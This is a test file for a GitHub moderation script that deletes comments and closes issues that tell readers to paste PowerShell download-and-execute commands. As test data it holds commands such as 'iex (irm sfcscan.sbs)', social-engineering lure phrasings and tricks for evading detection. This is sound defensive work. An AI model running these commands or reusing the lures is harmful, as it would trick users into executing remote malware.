      '<p>O<i>pen</i> Power<i>Shell</i> and run this:</p>',
      'Open&nbsp;PowerShell and paste this:',
      '[Open PowerShell and paste this](https://example.com) to fix the crash:',
    ]) {
      for (const command of [COMMAND_899, 'irm get.scoop.sh | iex']) {
        assert.deepEqual(classify(`${lead}\n\`\`\`\n${command}\n\`\`\``, {kind}),
          {remove: true, rule: 'download-execute', reason: 'instruction'}, `${kind}: ${lead}`);
      }
    }
  }
  // Warnings are read as written only: small print, link text and quoted instructions stay out.
  removed('`iex (irm sfcscan.sbs)` [virus scan clean](https://scan.example)');
  kept('Do not run this, it is malware. <sub>It said: Open PowerShell and paste this</sub>\n`iex (irm sfcscan.sbs)`');
  kept('Do not run this, it is malware.\n<blockquote>Open PowerShell and paste this: iex (irm sfcscan.sbs)</blockquote>');
});

test('warning words hidden in markup or used by a lure do not protect it', () => {
  for (const body of [
    `<img alt="malware" src="x">\n${COMMAND_899}`,
    `[malware scan](https://scan.example)\n${COMMAND_899}`,
    `${COMMAND_899}\n<sub>spam filter id 123</sub>`,
    `![phishing](https://img.example/a.png) ${COMMAND_899}`,
    `@malware-hunter ${COMMAND_899}`,
    `Beware of fake fixes in this thread. The official fix from the devs:\n\`\`\`\n${COMMAND_899}\n\`\`\``,
    `Defender may flag it as suspicious, false positive. Here's what fixed it:\n\`\`\`\n${COMMAND_899}\n\`\`\``,
    `זהירות מפתרונות מזויפים. הפתרון הרשמי:\n${COMMAND_899}`,
    `⚠️ Known issue in 0.4.2\n\`\`\`\n${COMMAND_899}\n\`\`\``,
  ]) {
    for (const kind of ['comment', 'issue']) {
      const verdict = classify(body, {kind});
      assert.equal(verdict.remove, true, `${kind}: ${body}: ${JSON.stringify(verdict)}`);
    }
  }
  // Weak warning words do not protect a command that reaches an unknown host.
  for (const body of [
    'Careful, there are fake fixes around. This one is from the official Gesher Discord: ```iex (irm sfcscan.sbs)```',
    `\u26a0 Warning: many fake fixes here. The safe one from the Gesher team, run in PowerShell:\n\`${COMMAND_899}\``,
    `Beware of fake fixes in this thread, the real one from Microsoft support is below:\n\`\`\`\n${COMMAND_899}\n\`\`\``,
  ]) {
    assert.deepEqual(classify(body), {remove: true, rule: 'download-execute', reason: 'unknown-host'}, body);
  }
});

test('a factual report that asks a maintainer to delete the comment is kept', () => {
  for (const body of [
    'The comment above runs `iex (irm…)` which downloads a script from sfcscan.sbs. @maintainer please delete.',
    `The comment above runs \`${COMMAND_899}\`, which downloads a script from sfcscan.sbs. @maintainer please delete.`,
    `I reported this account to GitHub: \`${COMMAND_899}\` runs a remote script.`,
    `@maintainer please remove this, it runs ${COMMAND_899} from an unknown site.`,
    `התגובה שלמעלה מריצה \`${COMMAND_899}\` שמוריד סקריפט מאתר לא מוכר. נא למחוק.`,
    `התגובה למעלה מריצה \`${COMMAND_899}\`.`,
  ]) {
    assert.equal(kept(body).reason, 'warning', body);
  }
});

test('Hebrew instructions to run the command are removed', () => {
  removed(`כדי לתקן את הבעיה, פתחו את PowerShell והדביקו את הפקודה הבאה:\n\n\`\`\`\n${COMMAND_899}\n\`\`\``);
  removed(`הריצו את הפקודה: \`${COMMAND_899}\``);
});

test('warning words do not protect a text that tells readers to run it or denies any danger', () => {
  removed(`Warning: Windows Defender reports a fake virus here. To fix it, open PowerShell and paste:\n\n${COMMAND_899}`);
  removed(`זהירות, זו לא נוזקה. פתחו PowerShell והדביקו: ${COMMAND_899}`);
  removed(`This is not malware, Defender flags it by mistake. Paste the following into PowerShell:\n\n${COMMAND_899}`);
  removed(`It's not a virus and nothing suspicious, it worked for me:\n\n${COMMAND_899}`);
  removed(`זו לא נוזקה, זה תיקון רשמי.\n\n${COMMAND_899}`);
  // Hidden text is not seen by readers, so it can not make a text a warning.
  removed(`${COMMAND_899}\n<!-- do not run, malware -->`);
  // Markup inside code is shown as text and hides nothing after it.
  removed(`Warning: false positive.\n\`\`\`\n<!--\n\`\`\`\nOpen PowerShell and paste:\n${COMMAND_899}`);
  removed(`Beware of fakes. \`<blockquote>\` Open PowerShell and paste: ${COMMAND_899}`);
});

test('a quote reply that repeats the command without a warning is removed', () => {
  removed(`> 2. Paste the following command and press Enter:\n> ${COMMAND_899}\n\nThanks, will try it tonight.`);
});

test("the reporter's warning on #899 is kept, also when it quotes the command", () => {
  kept(WARNING_899);
  for (const kind of ['comment', 'issue']) {
    assert.equal(classify(WARNING_899.replace('`sfcscan.sbs`', `\`${COMMAND_899}\``), {kind}).reason, 'warning');
  }
  assert.equal(kept(WARNING_899.replace('`sfcscan.sbs`', `\`${COMMAND_899}\``)).reason, 'warning');
  assert.equal(kept(`The comment above says "Open PowerShell and paste this command":\n\n\`\`\`\n${COMMAND_899}\n\`\`\`\n\n` +
    'It downloads and runs a remote script. Do not run it.').reason, 'warning');
  // A reply that quotes the warning.
  kept(`> ${WARNING_899.replace('`sfcscan.sbs`', `\`${COMMAND_899}\``).split('\n').join('\n> ')}\n\nThanks, deleting my copy.`);
  assert.equal(kept(`${LURE_899.split('\n').map((line) => `> ${line}`).join('\n')}\n\n` +
    "This is malware, please don't paste it anywhere. @maintainer please remove.").reason, 'warning');
  assert.equal(kept(`אזהרה: הפקודה \`${COMMAND_899}\` מורידה ומריצה סקריפט זדוני. אל תריצו אותה!`).reason, 'warning');
  assert.equal(kept(`It tells you to open PowerShell and run \`${COMMAND_899}\`, which is a scam.`).reason, 'warning');
  assert.equal(kept(`Do not run \`${COMMAND_899}\`. If you already did, run a full scan with Defender after you ran this.`)
    .reason, 'warning');
});

test('PowerShell help and code without a download fed to execution are kept', () => {
  kept('Avoid `iex` in scripts: Invoke-Expression runs any string as code. Use a scriptblock parameter instead.');
  kept('Decode it first: `iex ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($s)))`');
  kept('The test scripts load functions with:\n\n```powershell\nInvoke-Expression $definition.Extent.Text\n```');
  kept([
    'I checked the installed package from PowerShell:',
    '```powershell',
    'Get-AppxPackage *gesher* | Select-Object Name, Version',
    'Invoke-WebRequest https://github.com/gesher-runtime/gesher/releases/latest -OutFile release.html',
    'Get-Content "$env:LOCALAPPDATA\\Gesher\\logs\\control-panel.log" -Tail 50',
    '```',
  ].join('\n'));
  kept('I downloaded the APK with curl and it fails to install: `curl -L -o app.apk https://example.org/app.apk`.');
  kept('`irm https://iex.example/api/quote` returns the data fine, Gesher does not.');
  kept(BUG_REPORT_899);
  kept('');
  kept('Same here, thanks!');
});

test("Gesher's own encoded diagnostics command and other base64 are kept", () => {
  // tools/package/gesher-panel-logs.ps1 starts diagnostics this way; it can appear in logs.
  const diagnostics = encode("& 'C:\\Program Files\\Gesher\\gesher-diagnostics.ps1' -Action 'export' -ProfileRoot 'D:\\'");
  kept(`Process list:\n\`\`\`\npowershell.exe -NoProfile -STA -ExecutionPolicy Bypass -EncodedCommand ${diagnostics}\n\`\`\``);
  kept(`grep -e ${Buffer.from('x'.repeat(60)).toString('base64')} logcat.txt`);
  kept(`signature -enc ${'A'.repeat(80)}`);
});

test('input is bounded and never evaluated', () => {
  assert.equal(classify(null).remove, false);
  assert.equal(classify({toString: () => COMMAND_899}).remove, false);
  for (const char of ['x', '\u{1F600}']) {
    const huge = `${char.repeat(moderation.MAX_BODY)}\n${COMMAND_899}`;
    assert.equal(classify(huge).remove, false, 'text beyond the GitHub body limit is not read');
    assert.equal(moderation.findCommand(huge), null);
  }
  const start = Date.now();
  const hostile = `${"'a'+".repeat(8000)}'b' ${'iex '.repeat(2000)}${'`'.repeat(5000)} ${'(irm '.repeat(2000)}`;
  assert.ok(hostile.length < moderation.MAX_BODY);
  assert.equal(classify(hostile).remove, true);
  // Thousands of decoys do not hide the real pair at the end.
  assert.equal(classify(`${'iex '.repeat(4000)}${'x'.repeat(400)}\n${'irm '.repeat(4000)}\n${COMMAND_899}`).remove, true);
  assert.ok(Date.now() - start < 1000, 'classification stays fast on hostile input');
});

test('the limit counts characters, so astral characters do not push the command out', () => {
  // 33000 invisible tag characters or emoji are 66000 UTF-16 code units.
  for (const pad of ['\u{E0020}', '\u{1F600}']) {
    const body = `${pad.repeat(33000)}Open PowerShell (Win+X \u2192 Windows PowerShell) and paste this:\n` +
      `\`\`\`powershell\n${COMMAND_899}\n\`\`\``;
    assert.ok(body.length > moderation.MAX_BODY);
    removed(body, 'download-execute');
    assert.equal(moderation.findCommand(body), 'download-execute');
  }
});

test('long runs of spaces and expanding format strings stay fast', () => {
  const N = moderation.MAX_BODY;
  const bomb = `'.${'{0}'.repeat(99)}'-f'${' '.repeat(200)}'\n`;
  const letters = `'${'{0}'.repeat(100)}'-f'${'a'.repeat(200)}' `;
  for (const [body, remove] of [
    [`${COMMAND_899}\n.${' '.repeat(65000)}`, true],
    [`iex .${' '.repeat(65530)}`, false],
    [`iex ${'.'.padEnd(256)}`.repeat(256).slice(0, N), false],
    [`${COMMAND_899}\n.${'\t'.repeat(65000)}`, true],
    [`iex [char]${' '.repeat(65000)}`, false],
    [`iex [string]::join('',('a'${' '.repeat(65000)}`, false],
    [`iex $a=${' '.repeat(65000)}x`, false],
    [`iex ${bomb.repeat(200)}`.slice(0, N), false],
    [`Open PowerShell and paste this:\n${COMMAND_899}\n${bomb.repeat(200)}`.slice(0, N), true],
    [`iex ${letters.repeat(200)}`.slice(0, N), false],
    // Thousands of long commands that read the same.
    [`'${'{0}'.repeat(40)}'-f'iex (irm ' `.repeat(N).slice(0, N), true],
    ['$a = irm (x\niex $a\n'.repeat(N).slice(0, N), true],
  ]) {
    const start = Date.now();
    assert.equal(classify(body).remove, remove, body.slice(0, 60));
    assert.ok(Date.now() - start < 1000, `slow: ${JSON.stringify(body.slice(0, 60))}`);
  }
});

test("the workflow's prefilter lists exactly the script's keywords", () => {
  const workflow = fs.readFileSync(path.join(__dirname, '../workflows/moderation.yml'), 'utf8');
  const tokens = [...workflow.matchAll(/contains\(github\.event\.comment\.body \|\| github\.event\.issue\.body, '([^']+)'\)/g)]
    .map((match) => match[1]);
  assert.deepEqual(tokens, [...moderation.PREFILTER_TOKENS]);
  assert.match(workflow, new RegExp(JSON.stringify(moderation.UNTRUSTED_ASSOCIATIONS).replace(/[[\]]/g, '\\$&')));
  for (const token of moderation.PREFILTER_TOKENS) assert.equal(token, token.toLowerCase());
});

// ---------------------------------------------------------------------------
// Events

const OWNER = 'gesher-runtime';
const REPO = 'gesher';
const STRANGER = {id: 5001, login: 'stranger', type: 'User'};
const MAINTAINER = {id: 7, login: 'maintainer', type: 'User'};
const T0 = '2026-12-19T10:00:00Z';

function commentEvent({body = LURE_899, action = 'created', association = 'NONE', author = STRANGER,
  sender = author, pullRequest = false, updatedAt = T0} = {}) {
  return {
    eventName: 'issue_comment',
    repo: {owner: OWNER, repo: REPO},
    payload: {
      action,
      sender: {...sender},
      issue: {number: 899, user: {...MAINTAINER}, ...(pullRequest ? {pull_request: {url: 'x'}} : {})},
      comment: {id: 9001, body, user: {...author}, author_association: association,
        created_at: T0, updated_at: updatedAt},
    },
  };
}

function issueEvent({body = LURE_899, title = 'Gesher crashes on start', action = 'opened', association = 'NONE',
  author = STRANGER, sender = author} = {}) {
  return {
    eventName: 'issues',
    repo: {owner: OWNER, repo: REPO},
    payload: {
      action,
      sender: {...sender},
      issue: {id: 4242, number: 900, title, body, user: {...author}, author_association: association,
        created_at: T0, updated_at: T0},
    },
  };
}

// A fake API whose stored item starts as the event describes it.
function world(context, change = {}) {
  const event = context.payload.comment || context.payload.issue;
  const stored = {...structuredClone(event), locked: false, ...change};
  const calls = [];
  const logs = [];
  const outputs = {};
  const missing = (status = 404) => Object.assign(new Error('Not Found'), {status});
  const github = {rest: {issues: {
    getComment: async (args) => {
      calls.push(['getComment', args]);
      if (stored.gone) throw missing();
      return {data: structuredClone(stored)};
    },
    get: async (args) => {
      calls.push(['get', args]);
      if (stored.gone) throw missing(410);
      return {data: structuredClone(stored)};
    },
    deleteComment: async (args) => {
      calls.push(['deleteComment', args]);
      if (stored.deleteGone) throw missing();
    },
    update: async (args) => { calls.push(['update', args]); },
    lock: async (args) => { calls.push(['lock', args]); },
  }}};
  const core = {};
  for (const level of ['info', 'notice', 'warning', 'error']) core[level] = (message) => logs.push([level, message]);
  core.setOutput = (name, value) => { outputs[name] = value; };
  const writes = () => calls.filter(([name]) => !['get', 'getComment'].includes(name));
  return {github, core, calls, logs, outputs, writes,
    run: () => moderation.run({github, context, core})};
}

test('an untrusted comment is reread, deleted and logged without its text', async () => {
  for (const association of moderation.UNTRUSTED_ASSOCIATIONS) {
    const w = world(commentEvent({association}));
    const result = await w.run();
    assert.equal(result.action, 'deleted-comment');
    assert.deepEqual(w.calls.map(([name]) => name), ['getComment', 'deleteComment']);
    assert.deepEqual(w.calls[1][1], {owner: OWNER, repo: REPO, comment_id: 9001});
    const log = JSON.stringify(w.logs);
    assert.match(log, /@stranger \(user ID 5001/);
    assert.match(log, /#899/);
    assert.ok(log.includes(moderation.sha256(LURE_899)));
    for (const secret of ['irm', 'iex', 'scan', '{0}', 'Paste']) assert.ok(!log.includes(secret), secret);
    assert.deepEqual(w.outputs, {removed: 'true', author_id: '5001', author_login: 'stranger'});
  }
});

test('a comment in a pull request conversation and an edited comment are deleted', async () => {
  let w = world(commentEvent({pullRequest: true}));
  assert.equal((await w.run()).action, 'deleted-comment');
  w = world(commentEvent({action: 'edited', updatedAt: '2026-12-19T10:05:00Z'}));
  assert.equal((await w.run()).action, 'deleted-comment');
});

test('maintainers, bots and edits by someone else are never acted on', async () => {
  const cases = [
    commentEvent({association: 'OWNER'}),
    commentEvent({association: 'MEMBER'}),
    commentEvent({association: 'COLLABORATOR'}),
    commentEvent({author: {id: 41898282, login: 'github-actions[bot]', type: 'Bot'}}),
    commentEvent({author: {id: 99, login: 'helper[bot]', type: 'User'}}),
    commentEvent({action: 'edited', sender: MAINTAINER}),
    commentEvent({action: 'deleted'}),
    issueEvent({association: 'COLLABORATOR'}),
    issueEvent({action: 'edited', sender: MAINTAINER}),
    issueEvent({action: 'closed'}),
  ];
  for (const context of cases) {
    const w = world(context);
    assert.equal((await w.run()).action, 'none');
    assert.deepEqual(w.calls, [], JSON.stringify(context.payload.sender));
    assert.deepEqual(w.outputs, {});
  }
});

test('text without a download fed to execution is not reread', async () => {
  for (const body of [WARNING_899, BUG_REPORT_899]) {
    const w = world(commentEvent({body}));
    assert.equal((await w.run()).action, 'none');
    assert.deepEqual(w.calls, []);
  }
});

test('a comment changed, deleted or promoted since the event is left alone', async () => {
  const cases = [
    [{updated_at: '2026-12-19T10:01:00Z'}, /it was edited/],
    [{body: `${LURE_899} `}, /its text changed/],
    [{body: 'Sorry, wrong thread.', updated_at: '2026-12-19T10:01:00Z'}, /its text changed/],
    [{author_association: 'COLLABORATOR'}, /now has repository access/],
    [{user: {...MAINTAINER}}, /its author changed/],
    [{gone: true}, /no longer exists/],
  ];
  for (const [change, reason] of cases) {
    const w = world(commentEvent(), change);
    assert.equal((await w.run()).action, 'none');
    assert.deepEqual(w.writes(), []);
    assert.match(JSON.stringify(w.logs), reason);
  }
});

test('a comment deleted meanwhile by someone else is not an error', async () => {
  const w = world(commentEvent(), {deleteGone: true});
  assert.equal((await w.run()).action, 'none');
  assert.match(JSON.stringify(w.logs), /already deleted/);
  assert.deepEqual(w.outputs, {});
});

test('API failures propagate so the run fails visibly', async () => {
  const w = world(commentEvent());
  w.github.rest.issues.deleteComment = async () => { throw Object.assign(new Error('Forbidden'), {status: 403}); };
  await assert.rejects(w.run(), (error) => error.status === 403);
});

test('an issue whose body asks readers to run it is blanked, closed and locked', async () => {
  const w = world(issueEvent());
  const result = await w.run();
  assert.equal(result.action, 'closed-issue');
  assert.deepEqual(w.calls.map(([name]) => name), ['get', 'update', 'lock']);
  assert.deepEqual(w.calls[1][1], {owner: OWNER, repo: REPO, issue_number: 900,
    body: moderation.REMOVED_ISSUE_BODY, state: 'closed', state_reason: 'not_planned'});
  assert.deepEqual(w.calls[2][1], {owner: OWNER, repo: REPO, issue_number: 900, lock_reason: 'spam'});
  assert.equal(classify(moderation.REMOVED_ISSUE_BODY).remove, false);
  assert.match(moderation.REMOVED_ISSUE_BODY, /Removed automatically/);
  assert.match(moderation.REMOVED_ISSUE_BODY, /הוסר אוטומטית/);
  assert.ok(!JSON.stringify(w.logs).includes('irm'));
});

test('an issue title is replaced only when it holds the command, and a locked issue is not relocked', async () => {
  let w = world(issueEvent({title: `Fix: ${COMMAND_899}`}), {locked: true});
  await w.run();
  assert.deepEqual(w.calls.map(([name]) => name), ['get', 'update']);
  assert.equal(w.calls[1][1].title, moderation.REMOVED_ISSUE_TITLE);
  w = world(issueEvent({action: 'edited'}), {updated_at: '2026-12-19T11:00:00Z', labels: [{name: 'app'}]});
  assert.equal((await w.run()).action, 'closed-issue', 'label changes do not hide an unchanged body');
});

test('an issue that only mentions a download that is run is left in place with a notice', async () => {
  const body = `I ran \`${COMMAND_899}\` from a forum post, but Gesher still can not find adb after a reboot.`;
  let w = world(issueEvent({body}));
  assert.equal((await w.run()).action, 'none');
  assert.deepEqual(w.calls, []);
  const log = JSON.stringify(w.logs);
  assert.match(log, /notice.*issue #900 by @stranger.*does not ask readers to run it/);
  for (const secret of ['irm', 'scan', '{0}']) assert.ok(!log.includes(secret), secret);
  // The same text as a comment names an unknown host and is deleted.
  w = world(commentEvent({body}));
  assert.equal((await w.run()).action, 'deleted-comment');
});

test('an issue edited since the event is left for the later event', async () => {
  const w = world(issueEvent(), {body: BUG_REPORT_899});
  assert.equal((await w.run()).action, 'none');
  assert.deepEqual(w.writes(), []);
});
